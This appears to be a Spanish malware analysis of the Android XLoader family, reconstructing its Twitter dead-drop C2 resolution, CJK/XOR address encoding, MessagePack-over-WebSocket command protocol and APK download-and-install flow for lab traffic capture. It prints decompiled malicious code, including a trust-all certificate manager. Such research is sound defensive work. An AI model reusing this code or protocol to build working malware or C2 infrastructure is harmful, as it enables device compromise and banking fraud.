XLoader para Android, identificado por MITRE ATT&CK como [S0318](https://attack.mitre.org/software/S0318/), es una familia maliciosa para Android (aunque también existe una versión iOS) relacionada con campañas dirigidas principalmente contra usuarios asiáticos. La muestra estudiada se presenta como una aplicación pornográfica orientada a Corea del Sur y coincide con la variante descrita por [Trend Micro](https://www.trendmicro.com/en_us/research/19/d/new-version-of-xloader-that-disguises-as-android-apps-and-an-ios-profile-holds-new-links-to-fakespy.html). La muestra ha sido seleccionada por su capacidad de resolver la dirección del C2 a partir de una petición a Twitter y por sus capacidades adicionales asociadas a técnicas detectables en red. El uso de cuentas de Twitter para esconder la dirección del servicio de C&C hace que el despliegue de la familia sea especialmente robusto. Algunas cuentas usadas cuando el malware estaba operativo son:

![Captura del análisis de DressCode](<images/TwitterAccountsXLoader.jpg>)

El estudio de la muestra analizada ha generado unos resultados interesantes. XLoader hace uso de una gran cantidad de técnicas detectables a nivel de red. El objetivo en nuestro caso es obtener una captura de tráfico que las abarque todas. Las técnicas incluidas son:

- **[T1481.001, Dead Drop Resolver](https://attack.mitre.org/techniques/T1481/001/).** La muestra consultará la cuenta regional de Twitter, extraerá de su título la dirección y el puerto del servidor de mando y control (C2) y abrirá después una conexión directa con ese extremo. 
- **[T1509, Non-Standard Port](https://attack.mitre.org/techniques/T1509/).** El canal directo de mando y control utilizará el puerto `28833`, seleccionado entre los indicadores publicados para la familia.
- **[T1407, Download New Code at Runtime](https://attack.mitre.org/techniques/T1407/).** La muestra es capaz de descargar un mapa de paquetes y una APK adicional.
- **[T1604, Proxy Through Victim](https://attack.mitre.org/techniques/T1604/).** El protocolo C&C permite hacer uso de un Proxy el cual solo es capaz de actuar sobre HTTP. Es decir, de querer usarse el Proxy para efectuar ataques, los ataques estarán limitados a trabajar sobre HTTP al contrario de otros malwares estudiados, los cuales permiten plena libertad gracias a SOCKS4/SOCKS5.
- **[T1428, Exploitation of Remote Services](https://attack.mitre.org/techniques/T1428/).** La petición originada por el teléfono reproducirá la explotación de [CVE-2014-6271](https://nvd.nist.gov/vuln/detail/CVE-2014-6271), conocida como Shellshock, contra un servicio CGI emulado. 

El protocolo HTTP aparecerá en tres conversaciones: las consultas a Twitter, protegidas mediante HTTPS; la navegación independiente del `WebView`; y la petición dirigida al servicio CGI vulnerable. El canal C2 no utiliza HTTP: después de establecer TCP, o TLS cuando corresponda, intercambia directamente tramas binarias con formato RFC 6455 (**Protocolo WebSocket)**.

El flujo de comunicación incluirá además la consulta de `fdgoer343`, una segunda cuenta de Twitter cuyo título proporciona una URL que la aplicación abre en su `WebView`. A lo largo del documento se denominará **cuenta del WebView**. Esta conversación reutiliza el código de extracción y decodificación usado sobre el contenido devuelto de Twitter para la resolución del C&C, pero en este caso el resultado tras decodificar es una URL. Posteriormente, la petición a dicha URL sobrepone la pantalla de la víctima. El código solo demuestra la carga de una URL controlada remotamente: no permite determinar si el contenido histórico suplantaba una entidad bancaria, mostraba material pornográfico o cumplía otra finalidad. Desafortunadamente, la referencia tampoco lo aclara con precisión.

Los fragmentos siguientes proceden del código descompilado. Cuando la ofuscación o las colisiones de nombres dificultan su lectura, se normalizan identificadores locales y nombres de métodos auxiliares, pero se conservan las constantes, el orden de operaciones, los tipos y las condiciones que determinan el tráfico.

El análisis se apoya en la APK original y en su exportado de JADX:

| Artefacto estudiado | Identidad                                                                                     | SHA-256                                                            |
| ------------------- | --------------------------------------------------------------------------------------------- | ------------------------------------------------------------------ |
| APK original        | Paquete `ufD.wykyx.vlhvh`; etiqueta `SEX kr porn`; versión 1.0.0; API mínima 14 y objetivo 21 | `332e68d865009d627343b89a5744843e3fde4ae870193f36b82980363439a425` |

### División de canales de red

#### Direccionamiento del PCAP publicado

Los PCAP finales del estudio se remapearon después de la captura para evitar que las IP privadas de servicios emulados activen reglas de política. Los comandos, datos del APK y ejemplos históricos que aparecen más abajo describen el laboratorio **original**; no se cambian retroactivamente. Para analizar o citar el PCAP final se usan estas direcciones:

| IP del laboratorio original | IP en el PCAP final |
| --- | --- |
| `10.230.31.11` | `11.230.31.11` |
| `10.230.31.20` | `11.230.31.20` |
| `10.230.31.30` | `11.230.31.30` |
| `10.230.31.53` | `11.230.31.53` |

La transformación conserva paquetes y contenido salvo las direcciones equivalentes de cabecera y, cuando aplica, DNS o literales de aplicación. El mapa y los hashes están en `02-analysis/metadata/inventario/REMAPEO_IPS_PUBLICAS_20261227.md`. Estas IP públicas son sustitutos sintéticos para capturas aisladas, no atribuciones de los servicios reales.

Al extraer el PCAP de proxy se ajustó el cierre del flujo TCP original a ese tramo: FIN en la trama 8 y RST en la 11. El ajuste no representa una acción adicional del malware.


Antes de desarrollar el flujo conviene separar las comunicaciones que podrán aparecer en la captura:

| Canal                             | Uso                                                                                                                                         |
| --------------------------------- | ------------------------------------------------------------------------------------------------------------------------------------------- |
| DNS                               | Resolución de `twitter.com` y de los nombres usados para el contenido del `WebView` y el servicio CGI vulnerable.                           |
| HTTPS hacia Twitter               | Recuperación de la dirección y el puerto del C2 mediante la cuenta `sdfghuio342`, y de la URL del `WebView` mediante el perfil `fdgoer343`. |
| HTTP del `WebView`                | Carga independiente de la URL obtenida desde `fdgoer343`. No transporta órdenes del C2.                                                     |
| Canal directo con el C2           | Tramas binarias sobre TCP y, si la cadena comienza por `ssl://`, sobre TLS.                                                                 |
| HTTP hacia el servicio vulnerable | Petición Shellshock originada por el teléfono a partir de la orden `http`; la cual permite generar un proxy con dicho protocolo.            |

La APK adicional viaja dentro del canal C2, no mediante una descarga HTTP independiente.

#### Dos usos independientes de TLS

La muestra puede usar TLS en dos conexiones diferentes: el HTTPS empleado para consultar Twitter y, de forma opcional, el canal directo con el C2. Cada conexión se configura por una ruta de código distinta y no comparte necesariamente las mismas reglas de validación de certificados.

Para el acceso HTTPS a Twitter, el código fija `TLSv1.2` e instala globalmente en `HttpsURLConnection` un `X509TrustManager` cuyas comprobaciones de confianza están vacías. En consecuencia, esta ruta acepta una cadena de certificados no confiable. Sin embargo, no reemplaza el `HostnameVerifier`, que comprueba que el certificado corresponde al nombre solicitado. Para `https://twitter.com/...`, el certificado del servicio emulado debe incluir `DNS:twitter.com` en la extensión `subjectAltName` o SAN. No conviene depender solo del nombre común o CN, cuyo tratamiento varía entre versiones de Android.

```java
System.setProperty("https.protocols", "TLSv1.2");
TrustManager[] trustManagers = { new X509TrustManager() {
    public void checkClientTrusted(X509Certificate[] chain, String authType) {}
    public void checkServerTrusted(X509Certificate[] chain, String authType) {}
    public X509Certificate[] getAcceptedIssuers() { return null; }
}};

SSLContext context = SSLContext.getInstance("TLS");
context.init(null, trustManagers, new SecureRandom());
HttpsURLConnection.setDefaultSSLSocketFactory(context.getSocketFactory());
```

El C2 utiliza otra ruta TLS. Si el texto decodificado comienza por `ssl://`, el programa lo sustituye por `wss://`; la biblioteca crea entonces un `SSLSocket` con `SSLSocketFactory.getDefault()`. No hereda la fábrica permisiva instalada en `HttpsURLConnection`. Por tanto, el certificado del C2 debe encadenar con una autoridad aceptada por el almacén del sistema o incorporarse de forma controlada a ese almacén. La biblioteca no configura verificación de identidad del extremo ni llama a un verificador de nombre para esa conexión directa. La exigencia comprobada es la confianza de la cadena del TLS predeterminado. Si no aparece `ssl://`, se usa `ws://` y  por lo tanto no hay TLS.

### Configuraciones

Algunos comportamientos del malware dependen de la configuración regional del dispositivo infectado. El código obtiene este dato mediante `Locale.getDefault()` y busca en su representación textual los identificadores `ko` y `ja`.  En la muestra analizada se han comprobado dos efectos: la región determina qué cuenta de Twitter se consulta por defecto para localizar el C2 y, después de establecer el canal, una región que contiene `ko` evita una llamada adicional identificada en código como `openbrowser2`.

#### Selección regional de cuentas

La información correspondiente a las cuentas de Twitter a consultar se encuentra en `addr_accounts`. Su valor predeterminado es:

`sdfghuio342|asdqweqweqeqw|ukenivor3`

```java
String accounts = preferences.getString(
    "addr_accounts",
    "sdfghuio342|asdqweqweqeqw|ukenivor3"
);
List values = split(accounts, '|');
String locale = Locale.getDefault().toString();

if (locale.contains("ko")) {
    account = preferences.getString("account", (String) values.get(0));
} else if (locale.contains("ja")) {
    account = preferences.getString("account", (String) values.get(2));
} else {
    account = preferences.getString("account", (String) values.get(1));
}
```

Es decir, la correspondencia es:

| Configuración regional | Cuenta predeterminada |
| ---------------------- | --------------------- |
| Corea                  | `sdfghuio342`         |
| Japón                  | `ukenivor3`           |
| Otra                   | `asdqweqweqeqw`       |

Dado que el comportamiento del malware varía en función de la región configurada en el terminal, es necesario acotar el análisis a una región concreta. Esto permite simplificar el estudio y reducir la complejidad añadida durante el proceso de ingeniería inversa. En particular, se ha decidido centrar el análisis exclusivamente en el comportamiento asociado a dispositivos configurados para Corea.

### Arranque y bifurcación de los canales

La actividad principal inicia el servicio, configura el `WebView` y programa, unos 500 ms después, la invocación de `Loader.web(Activity, WebView)` mediante reflexión, es decir, localizando la clase y el método por su nombre durante la ejecución. El servicio invoca `Loader.start(Context, Intent, int[])` una sola vez por instancia. El arranque interactivo abre así dos ramas concurrentes:

```java
protected void onCreate(Bundle state) {
    super.onCreate(state);
    s.s(this);                         // startService(...)
    setContentView(R.layout.web);
    new Handler().postDelayed(new WebRunnable(), 500L);
}

// WebRunnable.run()
loaderClass.getMethod("web", Activity.class, WebView.class)
    .invoke(loaderInstance, activity, webView);
```

- El servicio consulta la cuenta regional para obtener el C2.
- `Loader.web` crea otro hilo, consulta `fdgoer343`, decodifica la URL resultante y la entrega al `WebView`.

Al comenzar, `Loader.start` incrementa el contador persistente `create`; en una primera ejecución su valor comunicado será 1. También crea la notificación del servicio, mantiene la CPU activa mediante un `PARTIAL_WAKE_LOCK`, crea o limpia el directorio `/.update2/`, inventaría los paquetes instalados, registra los receptores de eventos de Android y da de alta los métodos remotos que podrá invocar el C2, incluido `http`. La limpieza de `/.update2/` elimina cualquier APK que hubiera quedado de una ejecución anterior.

### Estructura general del Dead Drop Resolver

#### Acceso HTTP a Twitter

Para cada cuenta, `Loader.a(String)` inserta el nombre del perfil en la plantilla predeterminada `https://twitter.com/%s`. La solicitud lógica es:

```java
HttpURLConnection connection =
    (HttpURLConnection) new URL(url).openConnection();

connection.setConnectTimeout(7000);
connection.setReadTimeout(15000);
connection.setRequestMethod("GET");
connection.setUseCaches(false);
connection.setInstanceFollowRedirects(true);
connection.addRequestProperty(
    "User-Agent",
    "Mozilla/5.0 (Windows NT 6.3; WOW64) Chrome/41.0.2272.118"
);
connection.addRequestProperty("Accept", "text/html,*/*;q=0.8");
connection.addRequestProperty("Accept-Encoding", "gzip");
connection.addRequestProperty("Accept-Language", "zh-CN,zh;q=0.8,en;q=0.6");
connection.addRequestProperty("Cache-Control", "no-cache");
connection.connect();
```

Una respuesta con código 2xx se lee por completo. Si `Content-Encoding` es exactamente `gzip`, el cuerpo se descomprime con `GZIPInputStream`. Para otros códigos devuelve una matriz de bytes vacía, salvo en un 3xx, que representa una redirección: en ese caso vuelve a ejecutar la descarga con la URL resultante de `getURL()`. 

```java
int responseClass = connection.getResponseCode() / 100;
if (responseClass != 2) {
    return responseClass == 3
        ? download(connection.getURL().toString())
        : new byte[0];
}

byte[] body = readAll(connection.getInputStream());
return "gzip".equals(connection.getHeaderField("Content-Encoding"))
    ? gunzip(body)
    : body;
```

La petición de resolución del servidor C&C tiene esta forma. Las demás cabeceras mostradas se añaden expresamente mediante `addRequestProperty`.

```http
GET /sdfghuio342 HTTP/1.1
Host: twitter.com
User-Agent: Mozilla/5.0 (Windows NT 6.3; WOW64) Chrome/41.0.2272.118
Accept: text/html,*/*;q=0.8
Accept-Encoding: gzip
Accept-Language: zh-CN,zh;q=0.8,en;q=0.6
Cache-Control: no-cache
```

#### Extracción del título

En cuanto a la respuesta de dicha petición, se codifica el valor mediante caracteres Han (los caracteres ideográficos empleados históricamente en la escritura china). A lo largo del documento serán nombrados con la abreviatura CJK. 

La expresión regular predeterminada se encuentra en el bloque de código inferior. `Matcher.find()` busca una coincidencia en cualquier posición del HTML; no exige que el título sea el primer elemento del documento ni que se cierre inmediatamente. 

```java
String pattern = preferences.getString(
    "addr_pattern",
    "<title>abcd([\\u4e00-\\u9fa5]+?) "
);
Matcher matcher = Pattern.compile(pattern).matcher(html);
String encoded = null;
if (matcher.find()) {
    encoded = matcher.group(1);
}
if (encoded != null) {
    address = com.p.a(encoded);
}
```

Para emular el protocolo C&C, el servidor solo necesitará un documento HTML válido cuyo título contenga esa expresión y no será necesario imitar la página completa de Twitter. Un ejemplo de documento, contenido en la respuesta HTTP necesaria sería:

```http
HTTP/1.1 200 OK
Date: <fecha HTTP>
Content-Type: text/html; charset=utf-8
Content-Length: <longitud UTF-8 del documento>
Cache-Control: no-store
Connection: close

<!doctype html><html><head><meta charset="utf-8"><title>abcd<CJK_C2> </title></head><body></body></html>
```

#### Decodificación CJK

Los caracteres extraídos aún no representan directamente una dirección legible. La aplicación transforma cada carácter CJK en un carácter de texto claro mediante una resta, un desplazamiento de bits y una operación XOR, con la clave `beg`. Para la posición `i`, la muestra calcula:

```java
public static String decode(String value) {
    char[] output = new char[value.length()];
    int keyIndex = 0;
    for (int i = 0; i < value.length(); i++) {
        output[i] = (char) (
            ((value.charAt(i) - 19968) >> 3)
            ^ "beg".charAt(keyIndex)
        );
        keyIndex = (keyIndex + 1) % 3;
    }
    return new String(output);
}
```

$$
P[i] = \left(\left(E[i] - 19968\right) \gg 3\right) \oplus K[i \bmod 3]
$$

`E[i]` es el carácter CJK capturado, `P[i]` el carácter de texto claro y `K` la clave `beg`. La clave tiene periodo tres: `b`, `e`, `g`, `b`, `e`, `g` y así sucesivamente. El desplazamiento de tres bits descarta el resto inferior del valor CJK.

La inversión necesaria para poder codificar la dirección que se seleccione en una fase experimental es:

$$
E[i] = 19968 + \left(\left(P[i] \oplus K[i \bmod 3]\right) \ll 3\right) + r[i],
\qquad 0 \leq r[i] \leq 7
$$

Los ocho valores posibles de `r[i]` se decodifican igual porque sus tres bits inferiores se eliminan. Por simplicidad se elegirá, por ejemplo, `r[i] = 0` en todas las posiciones. 

Como se comentó al inicio, si comienza por `ssl://`, la muestra abre una conexión TCP protegida con TLS. En cualquier otro caso, abre una conexión TCP sin cifrado. Para este estudio, se usará la segunda opción provocando que el texto viaje en crudo.

```java
String decoded = resolve(account);
if (decoded != null) {
    String address;
    if (decoded.startsWith("ssl://")) {
        address = decoded.replace("ssl://", "wss://");
    } else {
        address = "ws://" + decoded;
    }
    preferences.edit().putString("last_addr", address).apply();
    return address;
}

String previous = preferences.getString("last_addr", "");
return !previous.isEmpty() ? previous : null;
```

#### Fallos y reintentos

Si falla la petición a Twitter, la extracción mediante la expresión regular o la decodificación, la función devuelve nulo y registra `DNS ERROR`, aunque el problema real no tenga por qué estar en DNS (sería extraño teniendo en cuenta la popularidad de la red social). La petición se reintenta de manera iterativa. En el sexto fallo intenta enviar por correo un aviso alternativo con el texto `DNS ERROR`. 

En cambio, los fallos de la conexión C2 se contabilizan por separado. Existe un planificador con hasta diez reintentos y al sexto error general también se intenta el aviso por correo. El cierre elimina las peticiones pendientes y vuelve a iniciar la conexión, incluida una nueva consulta a Twitter. 

### Consulta de `fdgoer343` y carga del `WebView`

`Loader.web` ejecuta en un hilo nuevo el mismo `Loader.a(String)`, con `fdgoer343`. Se repiten el HTTPS, las cabeceras, la expresión regular y el algoritmo CJK. La diferencia está en el consumidor: el resultado se entrega directamente a `WebView.loadUrl` en el hilo principal.

```java
public final void run() {
    final String url = Loader.this.a("fdgoer343");
    new Handler(Looper.getMainLooper()).post(new Runnable() {
        public final void run() {
            webView.loadUrl(url);
        }
    });
}
```

La consulta anterior reutiliza exactamente el mismo cliente HTTP. Por tanto, el mensaje tiene la misma forma y solo cambia la cuenta:

```http
GET /fdgoer343 HTTP/1.1
Host: twitter.com
User-Agent: Mozilla/5.0 (Windows NT 6.3; WOW64) Chrome/41.0.2272.118
Accept: text/html,*/*;q=0.8
Accept-Encoding: gzip
Accept-Language: zh-CN,zh;q=0.8,en;q=0.6
Cache-Control: no-cache
```

La cadena decodificada debe incluir un esquema navegable completo, normalmente `http://` o `https://`. 

### Estructura general del canal C2

Se hace uso de una arquitectura RPC, la cual está definida en la clase `com.g`. Cada solicitud contiene un nombre de método, parámetros y un identificador incremental; la respuesta reutiliza ese identificador para completar la llamada pendiente. La serialización concreta se desarrolla después de describir el transporte.

#### Transporte real

La biblioteca de transporte recibe la URI construida a partir del valor de Twitter y tiene un tiempo máximo de 7.000 ms para abrir la conexión. Genera la instancia y finalmente activa `SO_KEEPALIVE`.

```java
t socket = new y().a(uri, 7000);
socket.a(listener);
peer.a(socket.g());
peer.a().a(60000L);
peer.a().f().setKeepAlive(true);
```

Como ya se comento al la introducción a la muestra, la muestra utiliza el protocolo WebSocket. En `com.b.a.a.t.q()` se obtienen los flujos de entrada y salida de la conexión, mientras que los dos métodos que deberían escribir una negociación HTTP y validar su respuesta están vacíos. Como recordatorio, WebSocket es un protocolo híbrido el cual se apoya en HTTP para generar su propia negociación. La muestra es extraña en este aspecto puesto que omite la negociación, transmitiendo tramas de datos directamente.

```java
private Map<String, List<String>> q() throws w {
    Socket socket = socketConnector.a();
    aa input = input(socket);
    ac output = output(socket);
    String key = randomKey();
    writeHandshake(output, key);
    Map<String, List<String>> headers = readHandshake(input, key);
    this.i = input;
    this.j = output;
    return headers;
}

private void writeHandshake(ac output, String key) {
    return;
}

private Map<String, List<String>> readHandshake(aa input, String key) {
    return new HashMap<>();
}
```

Tras establecer TCP, o completar TLS en la variante cifrada, la primera carga de aplicación del canal C2 será una trama binaria con el formato definido por RFC 6455.

El escritor de la biblioteca conserva la estructura binaria de las tramas del protocolo y fuerza el bit de máscara en todas las enviadas por el cliente:

```java
public void writeFrame(z frame) {
    write((frame.opcode() & 15)
        | (frame.fin() ? 128 : 0)
        | (frame.rsv1() ? 64 : 0)
        | (frame.rsv2() ? 32 : 0)
        | (frame.rsv3() ? 16 : 0));

    int length = frame.payloadLength();
    write(length <= 125 ? length | 128 : length <= 65535 ? 254 : 255);
    writeExtendedLength(length);

    byte[] mask = randomBytes(4);
    write(mask);
    for (int i = 0; i < length; i++) {
        write((frame.payload()[i] ^ mask[i % 4]) & 255);
    }
}
```

Los campos `FIN`, `opcode`, `MASK`, las longitudes extendidas y la operación XOR con una máscara de cuatro octetos pertenecen a RFC 6455. XLoader utiliza el código de operación 2 para las cargas binarias y, conforme al RFC, enmascara las tramas enviadas por el cliente; el servidor responde sin máscara. El contenido de aplicación transportado en ellas corresponde a los objetos MessagePack descritos a continuación. 

#### MessagePack con semántica JSON-RPC 2.0

Las tramas binarias de datos usan MessagePack en ambos sentidos: el cliente lo emplea para sus solicitudes y notificaciones, y el servidor para las solicitudes que dirige al teléfono y para las respuestas. MessagePack representa mapas, matrices, cadenas, enteros y bloques de bytes de forma compacta. Los mapas siguen la estructura lógica de JSON-RPC 2.0 para identificar el método remoto, sus parámetros y el identificador que relaciona cada petición con su respuesta. No se transmite texto JSON: nombres como `jsonrpc`, `method`, `id`, `params` y `result` son claves de un mapa MessagePack. Las tramas de control, como `ping`, no contienen estos objetos RPC.

Una petición del cliente contiene `jsonrpc: "2.0"`, `method`, un `id` entero incremental y, cuando procede, `params`. Si el argumento ya es una matriz o un mapa, se usa directamente; cualquier otro objeto se envuelve en una matriz de un elemento. Si el método se invoca sin argumentos se omite `params`. Una notificación del cliente ignora `id`.

```java
requestId++;
Map request = mapOf(
    "jsonrpc", "2.0",
    "method", method,
    "id", Integer.valueOf(requestId)
);

if (argument != null) {
    if (argument instanceof Object[] || argument instanceof Map) {
        request.put("params", argument);
    } else {
        request.put("params", new Object[]{ argument });
    }
}

if (send(request)) {
    pending.put(Integer.valueOf(requestId), emitter);
}
```

Antes de escribir la trama, el mapa y todos sus valores se convierten a tipos MessagePack. Además, los `byte[]` se convierten en valores binarios.

```java
Value value = toValue(object);
ByteArrayOutputStream output = new ByteArrayOutputStream();
MessagePacker packer = MessagePack.newDefaultPacker(output);
packer.packValue(value);
packer.close();
webSocket.sendBinary(output.toByteArray());
```

La notación usada a continuación representa el objeto después de desempaquetarlo: `map` es un mapa de claves y valores, `array` una matriz y `bin` un bloque de bytes. 

```text
map {
  "jsonrpc": "2.0",
  "method":  <cadena>,
  "id":      <entero>,
  "params":  array [...] | map {...}       // campo omitido si el argumento es nulo
}
```

Una petición del servidor contiene `method`, `id` y `params`. El cliente busca el manejador registrado y responde con el mismo `id` y `result`. Si el manejador termina sin valor, `result` es nulo. Un error devuelve `error` con `code`, `message` y `data` opcional; los errores internos de manejador usan `-32603`. A la inversa, una respuesta del servidor a una petición cliente debe contener el `id` y `result` o `error`, y se correlaciona con el emisor pendiente.

```text
Petición del servidor:
map {"jsonrpc": "2.0", "method": <cadena>, "id": <entero>, "params": array [...]}

Respuesta correcta:
map {"jsonrpc": "2.0", "id": <mismo entero>, "result": <valor>}

Respuesta de error:
map {"jsonrpc": "2.0", "id": <mismo entero>,
     "error": map {"code": <entero>, "message": <cadena>, "data": <valor opcional>}}
```

#### Petición `hello` y consultas iniciales

La llamada `hello` comunica la identidad y el estado básico del dispositivo después de abrir el C2. No debe fijarse como la primera trama RPC: otras tareas pueden enviar antes llamadas conocidas como `state` u otros eventos. Este orden procede de la concurrencia interna de la muestra. Para el comando analizado, el código muestra sus doce parámetros y el orden en que se incorporan a la matriz:

```java
Object[] params = new Object[12];
params[0]  = deviceId(context);
params[1]  = Integer.valueOf(72);
params[2]  = Build.VERSION.RELEASE;
params[3]  = Build.MODEL + ":" + Build.DISPLAY;
params[4]  = Boolean.valueOf(rooted);
params[5]  = Integer.valueOf(preferences.getInt("shut", 0));
params[6]  = Boolean.valueOf(telephony.getSimState() == 5);
params[7]  = lineNumber;
params[8]  = telephonyId;
params[9]  = join(accountsAndMarkers, "\n");
params[10] = Long.valueOf(getFirstAppDate());
params[11] = Integer.valueOf(preferences.getInt("create", 0));

peer.call("hello", params).subscribe(new OnHello(), errorHandler);
```

La respuesta mínima del C2 es un mapa MessagePack con `jsonrpc: "2.0"`, el mismo `id` y `result: nil`. El valor nulo sigue considerándose una respuesta correcta: completa la petición pendiente y ejecuta el manejador `onHello`.

```text
Cliente a C2:
map {"jsonrpc": "2.0", "method": "hello", "id": h,
     "params": array [p0, p1, p2, p3, p4, p5, p6, p7, p8, p9, p10, p11]}

C2 a cliente:
map {"jsonrpc": "2.0", "id": h, "result": nil}
```

La respuesta a `hello` activa el método `onHello`. A partir de ese momento el cliente envía una  llamada `state` y las consultas `getSmsKW`, `is_call_rec_enable` e `is_show_fs_float_window`. Estas llamadas se añaden a cualquier notificación que las tareas concurrentes previamente mencionadas ya hubieran enviado antes de recibir la respuesta a `hello`.

```java
public void onHello(Object ignored) {
    sendState();
    peer.call("getSmsKW", null).subscribe(...);
    peer.call("is_call_rec_enable", null).subscribe(...);
    peer.call("is_show_fs_float_window", null).subscribe(...);

    if (Locale.getDefault().toString().contains("ko")) {
        return;
    }
    tryShowWebPage(getGoogleAccount());
}
```

Los enviado esta parametrizado de la siguiente manera:

1. La llamada `state`, con diez parámetros: operador de red, tipo de red refinado, cadena `MAC,pasarela_en_hexadecimal,SSID`, batería, nivel Wi-Fi de -1 a 9, estado de administrador, necesidad de excluir optimización de batería, pantalla apagada, modo de timbre y disponibilidad de estadísticas de uso.
2. La llamada `getSmsKW`, sin `params`.
3. La llamada `is_call_rec_enable`, sin `params`.
4. La llamada `is_show_fs_float_window`, sin `params`.

El servidor implementado responde a `hello`, respectivamente, con `nil`, una matriz vacía, `false` y `false`. Los identificadores dependen de las llamadas concurrentes anteriores; por ello, el servidor a implementar interesa que reutilice siempre el identificador recibido. La comprobación `getPkgMap` se activa de forma independiente a los cinco segundos.

```text
map {"jsonrpc": "2.0", "method": "state", "id": s, "params": array [10 valores]}
map {"jsonrpc": "2.0", "method": "getSmsKW", "id": k}
map {"jsonrpc": "2.0", "method": "is_call_rec_enable", "id": r}
map {"jsonrpc": "2.0", "method": "is_show_fs_float_window", "id": f}

Respuestas con el mismo id:
state -> nil; getSmsKW -> []; is_call_rec_enable -> false;
is_show_fs_float_window -> false
```

### Descarga de una APK adicional y T1407

#### Planificación y `getPkgMap`

La petición `getPkgMap`, correspondiente a la descarga de código trabaja en concurrencia con `hello` y no depende de que dicho mensaje sea resuelto correctamente. De hecho, funciona de manera iterativa, como podemos ver a continuación.

```java
if (!pkgCheckScheduled.get()) {
    pkgCheckScheduled.set(true);
    handler.postDelayed(new FirstPkgCheck(), 5000L);
}
sendHello();

public final void checkPackages() {
    if (installDialog == null || !installDialog.isShowing()) {
        peer.call("getPkgMap", new Boolean[]{ Boolean.valueOf(hasBankPackage()) })
            .subscribe(new PackageMapHandler(), errorHandler);
    }
    handler.postDelayed(new NextPkgCheck(), 500000L);
}
```

La llamada `getPkgMap` lleva un `id` incremental y un único parámetro booleano. Para calcularlo, XLoader comprueba si el dispositivo contiene alguna de las diez aplicaciones bancarias identificadas por estos nombres de paquete:

- `com.wooribank.pib.smart`
- `com.kbstar.kbbank`
- `com.ibk.neobanking`
- `com.sc.danb.scbankapp`
- `com.shinhan.sbanking`
- `com.hanabank.ebk.channel.android.hananbank`
- `nh.smart`
- `com.epost.psf.sdsi`
- `com.kftc.kjbsmb`
- `com.smg.spbs`

Esta lista no identifica las APK que el C2 va a transferir; solo determina el booleano comunicado en `getPkgMap`. Realmente esto solo servía como guía al operador del panel de comando y control. En nuestro caso, el valor será `false` y `params` aparecerá como la matriz MessagePack `[false]`.

```text
Cliente a C2:
map {"jsonrpc": "2.0", "method": "getPkgMap", "id": pm,
     "params": array [false]}
```

La respuesta utiliza dos niveles de MessagePack. El nivel exterior es la respuesta RPC normal; dentro de su campo `result` hay una matriz cuyo primer elemento es un bloque binario. Ese bloque no contiene todavía la APK: contiene un segundo objeto MessagePack. Al desempaquetarlo aparece un mapa en el que cada clave es el nombre del paquete nuevo y cada valor indica el paquete que debería sustituir, o `*` cuando no hay que sustituir ninguno. Por simplicidad, se decide  que se usará el dato controlado `{"lab.xloader.secondary": "*"}` en ese mapa interior.

```java
Object binary = ((Object[]) result)[0];
MapValue packageMap = MessagePack
    .newDefaultUnpacker((byte[]) binary)
    .unpackValue()
    .asMapValue();

for (Map.Entry<Value, Value> entry : packageMap.entrySet()) {
    String newPackage = entry.getKey().asStringValue().asString();
    String oldPackage = entry.getValue().asStringValue().asString();

    if (downloadActive || installed.contains(newPackage)
        || (!"*".equals(oldPackage) && !installed.contains(oldPackage))) {
        continue;
    }
    requestPackageData(newPackage, oldPackage);
    return;
}
```

La respuesta que debe construir el C2 emulado se interpreta en dos niveles:

```text
Nivel interior, serializado primero:
map {"lab.xloader.secondary": "*"}

Nivel exterior, enviado como carga RPC:
map {"jsonrpc": "2.0", "id": pm,
     "result": array [bin(<bytes MessagePack del mapa interior>)]}
```

La muestra recorre el mapa y toma la primera entrada elegible. No descarga si ya hay otra descarga activa, si el paquete nuevo figura en el inventario o si el valor anterior no es `*` y ese paquete anterior no está instalado. El orden de un mapa no debe utilizarse para provocar varias instalaciones; la respuesta prevista solo incluirá una entrada.

#### Solicitud `getPkgData`, escritura e instalación

La ruta se forma con `Environment.getExternalStorageDirectory().getPath() + "/.update2/"`. El archivo queda, por tanto, en `<almacenamiento_externo>/.update2/lab.xloader.secondary.apk`, normalmente equivalente a `/sdcard/.update2/lab.xloader.secondary.apk`. Si ya existe, el cliente no pide los datos y pasa al diálogo; la limpieza de `/.update2/` realizada durante el arranque permite que la primera comprobación continúe hasta `getPkgData`. Esta particularidad es positiva para la experimentación, puesto que con instalar y desinstalar la app es suficiente y no se necesita acceder al terminal del dispositivo para eliminar artefactos antiguos.

```java
String updateDirectory =
    Environment.getExternalStorageDirectory().getPath() + "/.update2/";
File file = new File(updateDirectory + newPackage + ".apk");
```

La respuesta debe llevar como `result` una matriz cuyo elemento 0 sea un valor binario con todos los bytes de la APK. No hay descarga HTTP independiente: los bytes están anidados en MessagePack y viajan en una o varias tramas binarias del canal C2. Al recibirlos, el cliente los escribe, cierra el archivo y desactiva el indicador.

```java
downloadActive = true;
peer.call("getPkgData", new String[]{ newPackage }).subscribe(result -> {
    byte[] apk = (byte[]) ((Object[]) result)[0];
    FileOutputStream output = new FileOutputStream(file);
    output.write(apk);
    output.close();
    downloadActive = false;
}, error -> {
    downloadActive = false;
});
```

```text
Cliente a C2:
map {"jsonrpc": "2.0", "method": "getPkgData", "id": pd,
     "params": array ["lab.xloader.secondary"]}

C2 a cliente:
map {"jsonrpc": "2.0", "id": pd,
     "result": array [bin(<APK completa>)]}
```

La respuesta del C2 incluirá la APK completa en el bloque binario de `result`. La biblioteca aplicará automáticamente la longitud extendida de RFC 6455 que corresponda al tamaño de la carga; la división posterior entre segmentos TCP no debe fijarse como parte del formato lógico. 

A continuación crea un diálogo no cancelable como ventana de superposición del sistema. Como el mapa decidido en el estudio usa `*`, no solicita una desinstalación previa. 

La instalación se solicita al sistema Android mediante un `Intent`: usa la acción `ACTION_VIEW`, una URI local creada con `Uri.fromFile(archivo)`, el tipo MIME de una APK y `FLAG_ACTIVITY_NEW_TASK`. Este paso es local, abre la interfaz del instalador y requiere la confirmación del usuario, además del permiso para instalar desde esa fuente cuando la versión de Android lo exija. El cliente espera después el evento `PACKAGE_ADDED`, que Android emite cuando el paquete nuevo queda instalado.

```java
Intent intent = new Intent();
intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
intent.setAction(Intent.ACTION_VIEW);
intent.setDataAndType(
    Uri.fromFile(file),
    "application/vnd.android.package-archive"
);
context.startActivity(intent);
```

Secuencialmente ocurre:

1. Elimina el archivo APK descargado.
2. Obtiene `getLaunchIntentForPackage("lab.xloader.secondary")`.
3. Añade `FLAG_ACTIVITY_NEW_TASK`.
